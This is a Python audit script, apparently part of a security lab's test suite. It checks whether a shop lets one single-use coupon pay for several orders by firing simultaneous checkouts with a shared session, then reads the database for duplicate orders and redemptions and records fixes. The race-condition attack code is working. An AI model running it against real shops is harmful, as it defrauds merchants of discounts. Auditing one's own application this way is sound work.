"""Coupon replay: can one single-use coupon pay for more than one order?

Report 1, A2. The lab spends a one-time coupon once, then fires several checkouts
at the same instant with that coupon still applied. If more than one of them
becomes an order, the shop gave the same discount twice.

What this script does
    - registers an account, which is issued SIGNUP30, and puts goods in the cart
    - applies the coupon and reads the discount
    - fires the checkouts at the same instant, with the same session
    - reads the orders, the redemption rows and the coupon's used_count
    - then tries the same coupon again, in sequence, after it was spent

Run:
    python audit/attacks/coupon_replay.py
"""

import os
import sys
import threading

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests

from common import UA, run

QUESTIONS = [
    ('product', 'which product id should the cart hold?', '3',
     '3 is the Cotton T-Shirt at $24.99'),
    ('quantity', 'how many units?', '2', ''),
    ('code', 'which one-time coupon should be replayed?', 'SIGNUP30',
     'the account is issued SIGNUP30 at registration'),
    ('requests', 'how many checkouts should be fired at the same instant?', '4',
     'two or more; four is what the report measured'),
]


def attack(app):
    answers = app.answers
    product = int(answers['product'])
    quantity = int(answers['quantity'])
    code = answers['code'].strip().upper()
    at_once = max(2, int(answers['requests']))

    buyer = app.client()
    name = app.account(buyer, 'couponracer')
    buyer.post('/cart/add/%d' % product, {'quantity': str(quantity)})
    buyer.post('/checkout', {'coupon_code': code})
    buyer.get('/checkout')

    coupon = app.db('SELECT id, code, discount_percent, used_count FROM coupons WHERE code=?',
                    (code,))
    if not coupon:
        raise SystemExit('There is no coupon %r in %s. Try SIGNUP30 or WELCOME10.'
                         % (code, app.db_path))
    print('%s: %d%% off, used_count %d before the race\n'
          % (code, coupon[0]['discount_percent'], coupon[0]['used_count']))

    cookies = buyer.session.cookies.get_dict()
    token = buyer.csrf
    results = []
    barrier = threading.Barrier(at_once)

    def fire():
        session = requests.Session()
        session.headers['User-Agent'] = UA
        for key, value in cookies.items():
            session.cookies.set(key, value)
        try:
            barrier.wait(timeout=10)
        except threading.BrokenBarrierError:
            pass
        try:
            response = session.post(app.base_url + '/checkout',
                                    data={'csrf_token': token}, timeout=25)
            results.append(response.status_code)
        except Exception as exc:                    # the failure is evidence too
            results.append(str(exc))

    threads = [threading.Thread(target=fire) for _ in range(at_once)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(30)

    orders = app.db('SELECT o.id, o.total_amount, o.discount_amount, o.coupon_code '
                    'FROM orders o JOIN users u ON u.id=o.user_id '
                    'WHERE u.username=? ORDER BY o.id', (name,))
    with_coupon = [order for order in orders if (order['coupon_code'] or '').upper() == code]
    redemptions = app.db('SELECT COUNT(*) AS n FROM coupon_redemptions cr '
                         'JOIN users u ON u.id=cr.user_id JOIN coupons c ON c.id=cr.coupon_id '
                         'WHERE u.username=? AND c.code=?', (name, code))[0]['n']
    after = app.db('SELECT used_count FROM coupons WHERE code=?', (code,))[0]['used_count']

    if len(with_coupon) > 1:
        app.finding('R1', 'one coupon on more than one order',
                    '%d of the %d simultaneous checkouts became orders carrying %s (order ids %s)'
                    % (len(with_coupon), at_once, code,
                       ', '.join(str(order['id']) for order in with_coupon)),
                    fix='claim the coupon inside the order transaction with a conditional update '
                        'or a unique redemption row, so only one request can spend it',
                    method='POST', path='/checkout')
    else:
        app.blocked('R1', 'one coupon on more than one order',
                    '%d of the %d simultaneous checkouts became an order carrying %s; the rest '
                    'found the cart already claimed'
                    % (len(with_coupon), at_once, code),
                    method='POST', path='/checkout')

    if redemptions > 1:
        app.finding('R2', 'redemption rows for the coupon',
                    '%d redemption rows for %s after one burst' % (redemptions, code),
                    fix='unique (user_id, coupon_id) on the redemption table')
    else:
        app.blocked('R2', 'redemption rows for the coupon',
                    '%d redemption row for %s, and used_count went %d to %d'
                    % (redemptions, code, coupon[0]['used_count'], after))

    # the same coupon again, in sequence, after the burst
    buyer.post('/cart/add/%d' % product, {'quantity': '1'})
    replay = buyer.post('/checkout', {'coupon_code': code})
    if 'already used' in replay.text.lower():
        app.blocked('R3', 'the same coupon again after it was spent',
                    'refused with "You have already used this coupon."',
                    response=replay, payload='coupon_code=%s' % code, method='POST',
                    path='/checkout')
    else:
        app.finding('R3', 'the same coupon again after it was spent',
                    'the coupon was accepted again after the order that used it',
                    fix='insert the redemption row inside the order transaction and rely on the '
                        'unique constraint',
                    response=replay, payload='coupon_code=%s' % code, method='POST',
                    path='/checkout')


if __name__ == '__main__':
    sys.exit(run('coupon_replay', 'Report 1, A2',
                 'Coupon replay: one single-use coupon, several orders', attack,
                 questions=QUESTIONS))
